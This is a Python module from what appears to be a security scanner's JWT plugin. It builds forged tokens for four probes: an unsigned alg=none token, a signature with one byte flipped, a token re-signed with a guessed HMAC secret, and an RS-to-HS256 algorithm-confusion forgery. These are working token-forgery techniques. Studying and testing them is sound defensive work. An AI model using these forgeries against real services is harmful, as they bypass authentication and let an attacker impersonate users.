"""The four token mutations of the JWT scanner, as pure functions with no network.

Every function here takes decoded pieces and returns strings or plans; nothing sends,
nothing reads a socket. The replayer (:mod:`pwnproxy.plugins.scanners.jwt.replayer`)
turns a :class:`ForgePlan` into wire bytes; the detector decides which plan to leave
for each replay. Keeping the mutations apart from the sending is what makes them
testable without a target.

* ``unsigned_token`` - ``{"alg":"none","typ":"JWT"}`` header, captured payload, empty
  signature;
* ``broken_signature_token`` - the captured signature with its **last byte flipped**
  (the signature control);
* ``hmac_with_key_token`` - the signature recomputed with an arbitrary HMAC secret
  keeping the token's own ``HS*`` algorithm (the reproduction behind the weak-secret
  technique);
* ``confusion_token`` - an ``RS*`` token re-signed as ``HS256`` with arbitrary key
  bytes as the secret (the algorithm-confusion technique).

A :class:`ForgePlan` names the slot, the action the replayer must take
(:data:`BASELINE`, :data:`DROP` or :data:`REPLACE`), the replacement token and the
technique the replay belongs to. The plan - never the payload string handed to
``replay`` - carries the token: the payload of a token holds the operator's claims
and the ``replay`` payload is registered by the core.
"""

from __future__ import annotations

import hmac
import json
from dataclasses import dataclass

from pwnproxy.plugins.scanners.jwt.tokens import DecodedToken, TokenSlot, b64url_encode

#: Algorithms whose signature this module can recompute (the weak-secret family),
#: mapped to the ``hashlib`` name ``hmac.new`` accepts as ``digestmod``.
HMAC_HASHES: dict[str, str] = {
    "HS256": "sha256",
    "HS384": "sha384",
    "HS512": "sha512",
}

#: Algorithm families that gate each technique.
HS_ALGORITHMS = frozenset(HMAC_HASHES)
RS_ALGORITHMS = frozenset({"RS256", "RS384", "RS512"})

#: Plan actions understood by :class:`~pwnproxy.plugins.scanners.jwt.replayer.JwtReplayer`.
BASELINE = "baseline"
DROP = "drop"
REPLACE = "replace"


@dataclass(frozen=True)
class ForgePlan:
    """What one replay must do to the captured request.

    Attributes:
        slot: The token slot the replay revolves around.
        technique: Name of the technique being probed (``""`` for controls and the
            baseline): the only thing the ``replay`` payload string carries.
        action: :data:`BASELINE` (send as captured), :data:`DROP` (empty the slot)
            or :data:`REPLACE` (put ``token`` where the slot was).
        token: The forged token of a :data:`REPLACE` plan (``None`` otherwise).
    """

    slot: TokenSlot
    technique: str
    action: str
    token: str | None = None


def sign_hmac(signing_input: bytes, secret: bytes, alg: str) -> bytes:
    """Return the HMAC-SHA* digest of ``signing_input`` under ``alg``."""
    return hmac.new(secret, signing_input, HMAC_HASHES[alg]).digest()


def unsigned_token(decoded: DecodedToken) -> str:
    """``alg=none`` header, captured payload and an **empty** signature."""
    header = b64url_encode(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode("utf-8"))
    return f"{header}.{decoded.payload_b64}."


def broken_signature_token(decoded: DecodedToken) -> str | None:
    """The captured token with its signature's last byte flipped.

    Base64url encoding is injective on byte values, so the re-encoded signature
    always differs from the captured one - the control really sends an altered
    signature, whatever the algorithm.

    Returns:
        The altered token, or ``None`` when there is no signature to alter (an
        ``alg=none`` capture): nothing can be proven about verification then.
    """
    signature = decoded.signature
    if not signature:
        return None
    altered = signature[:-1] + bytes([signature[-1] ^ 0xFF])
    return f"{decoded.header_b64}.{decoded.payload_b64}.{b64url_encode(altered)}"


def hmac_with_key_token(decoded: DecodedToken, secret: bytes) -> str | None:
    """Re-sign the captured ``header.payload`` with ``secret`` under the token's ``alg``.

    Returns:
        The token whose signature an HMAC holder of ``secret`` would produce, or
        ``None`` when the algorithm is not one of :data:`HMAC_HASHES`.
    """
    if decoded.alg not in HMAC_HASHES:
        return None
    signature = sign_hmac(decoded.signing_input, secret, decoded.alg)
    return f"{decoded.header_b64}.{decoded.payload_b64}.{b64url_encode(signature)}"


def confusion_token(decoded: DecodedToken, key_secret: bytes) -> str | None:
    """An ``RS*`` token re-signed as ``HS256`` with ``key_secret``.

    The header changes too (``alg`` becomes ``HS256``), so the signature covers the
    **new** header: that is exactly the shape a server vulnerable to algorithm
    confusion accepts.

    Returns:
        The forged token, or ``None`` when the algorithm is not one of
        :data:`RS_ALGORITHMS`.
    """
    if decoded.alg not in RS_ALGORITHMS:
        return None
    header = b64url_encode(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode("utf-8"))
    signing_input = f"{header}.{decoded.payload_b64}".encode("ascii")
    signature = sign_hmac(signing_input, key_secret, "HS256")
    return f"{header}.{decoded.payload_b64}.{b64url_encode(signature)}"


def baseline_plan(slot: TokenSlot) -> ForgePlan:
    """The captured request played again with no transform (the baseline control)."""
    return ForgePlan(slot=slot, technique="", action=BASELINE)


def without_token_plan(slot: TokenSlot) -> ForgePlan:
    """The request with the slot emptied out (the without-token control)."""
    return ForgePlan(slot=slot, technique="", action=DROP)


def replace_plan(slot: TokenSlot, technique: str, token: str) -> ForgePlan:
    """A probe that puts ``token`` where the slot was."""
    return ForgePlan(slot=slot, technique=technique, action=REPLACE, token=token)


def unsigned_plan(slot: TokenSlot, decoded: DecodedToken) -> ForgePlan:
    """The single-request probe of the ``alg=none`` technique."""
    return replace_plan(slot, "jwt-unsigned", unsigned_token(decoded))


def signature_control_plan(slot: TokenSlot, decoded: DecodedToken) -> ForgePlan | None:
    """The signature control, or ``None`` when the captured token has no signature."""
    altered = broken_signature_token(decoded)
    if altered is None:
        return None
    return replace_plan(slot, "", altered)


def confusion_plan(slot: TokenSlot, decoded: DecodedToken, key_secret: bytes) -> ForgePlan | None:
    """The probe of the confusion technique, or ``None`` when the algorithm is not ``RS*``."""
    forged = confusion_token(decoded, key_secret)
    if forged is None:
        return None
    return replace_plan(slot, "jwt-algorithm-confusion", forged)
